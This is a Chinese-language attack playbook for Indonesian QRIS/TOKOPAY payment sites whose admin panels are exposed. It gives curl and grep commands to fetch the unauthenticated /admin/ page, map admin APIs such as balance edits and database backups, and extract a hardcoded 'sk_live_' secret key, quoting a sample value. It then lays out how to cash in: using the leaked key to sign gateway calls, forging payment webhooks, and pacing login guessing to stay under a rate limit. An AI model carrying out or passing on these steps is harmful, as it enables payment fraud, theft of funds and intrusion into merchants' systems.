# Master Admin /admin/ 未鉴权暴露 + 前端硬编码支付网关 Secret Key

## 适用目标画像
自研 PHP/单页式管理后台，前台为 QRIS/TOKOPAY（印尼支付）收款或代付业务的站点。特征：
- `/admin/` 或 `/admin.html` 直接返回大体积 HTML（含完整后台 UI 与内联 JS）
- 管理 API 走 `/api/admin/*`，需 `Authorization: Bearer <adminToken>`
- 后台页面里有「QRIS 配置 / 支付网关设置」区块

## 前置条件
- 出网、可访问目标；带浏览器 UA（部分站点对空 UA/CDN 有策略差异）
- 无需任何账号/token 即可完成 1、2 步

## 步骤 1：确认后台前端无鉴权暴露
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131 Safari/537.36'
curl -sS -A "$UA" -o admin.html -w '%{http_code} %{size_download}\n' https://TARGET/admin/
grep -o '<title>[^<]*</title>' admin.html
```
判据：HTTP 200，返回体为数十万字节量级，title 为管理控制台（如「Master Admin Management Console」）。若被重定向到 /login 或返回 401/403 页，则该站不是此形态。

## 步骤 2：提取完整管理 API 地图
```bash
grep -oE '/api/(admin|payment)/[A-Za-z0-9/_.-]+' admin.html | sort -u
```
典型清单（决定后续攻击面与资金链路）：
- 认证：`/api/admin/login`（有速率限制，见下）
- 用户资产：`/api/admin/users`、`/api/admin/user/balance`（改任意用户余额）、`/api/admin/user/create|delete|reset-password`
- 交易/资金：`/api/admin/transactions`、`/api/admin/transaction/update`（审批）、`/api/admin/transaction/manual`（手工置单）
- 备份（可直接拖库）：`/api/admin/backup/create`、`/api/admin/backup/download/`、`/api/admin/backup/restore`、`/api/admin/backup/delete`
- 网关/配置：`/api/admin/qris-settings`、`/api/admin/config`、`/api/admin/stats`
- 回调：`/api/payment/qris/webhook`

## 步骤 3：抓前端硬编码支付网关密钥
```bash
grep -oiE '<input[^>]*id="[^"]*(secret|key|merchant)[^"]*"[^>]*>' admin.html
grep -oiE '(sk_live[A-Za-z0-9_\-]+|merchant[_-]?id[^,;"<]{0,40})' admin.html
```
实测样例形态（字段名可不同，模式一致）：
```html
<input type="password" id="qris-secret-key" ... value="sk_live_sp212_mega_tokopay_secure">
<input id="qris-merchant-id" ... value="M212-OFFICIAL">
```
判据：`sk_live_` 前缀的网关密钥 + merchant id 明文出现在被公开的 HTML 中。

## 步骤 4：判定管理 API 是否真有鉴权（避免误报为"后台接管"）
```bash
curl -sS -o /dev/null -w '%{http_code}\n' https://TARGET/api/admin/config
curl -sS -H 'Authorization: Bearer invalid' -o - https://TARGET/api/admin/config
```
实测结果：无 token → `401 {"success":false,"message":"Akses admin tidak terotorisasi"}`。
**含义**：后台前端+密钥公开 ≠ 后台权限已拿到。真正的提权需要 adminToken（口令点或令牌泄露）。

## 步骤 5：把密钥变现（资金链路上的两条路）
1. **网关侧复用**：用泄露的 `secret key` + `merchant id` 直接对上游 QRIS/TOKOPAY 网关签名调用（查单 / 创建交易 / 验签回调），或据 webhook 验签算法伪造回调确认到账 → 绕过平台直接动资金。先在沙箱/小金额验证签名算法与 endpoint。
2. **转向 adminToken**：`/api/admin/login` 控速试口令（或找 token 泄露），拿到后即可改余额、审批提现、下载备份。

## 失败/常见原因
- `/admin/` 返回登录页/401：后台放在别处（试 `/admin.html`、`/dashboard`、子域 admin.*）。
- 抓到的是"假密钥"（demo/占位、后端实际用环境变量）：需用 gateway 侧实测（签名是否被接受）证伪，别只看字符串。
- 管理 API 401 就断言"已接管后台"= 误报；必须区分前端暴露与 API 鉴权。
- 撞登录触发限速：实测 `/api/admin/login` 约 10 次即 429 并锁 15 分钟——小字典 + 慢速，遇 429 立即停 15 分钟以上，切勿并发。

## 结论口径
本类发现应记为 **exposure / hardcoded-credential（high）**：暴露面+密钥泄露成立；但"后台接管/资金下发"除非另拿到 adminToken 或密钥在网关侧被实际接受并产生到账，否则不得写成成功。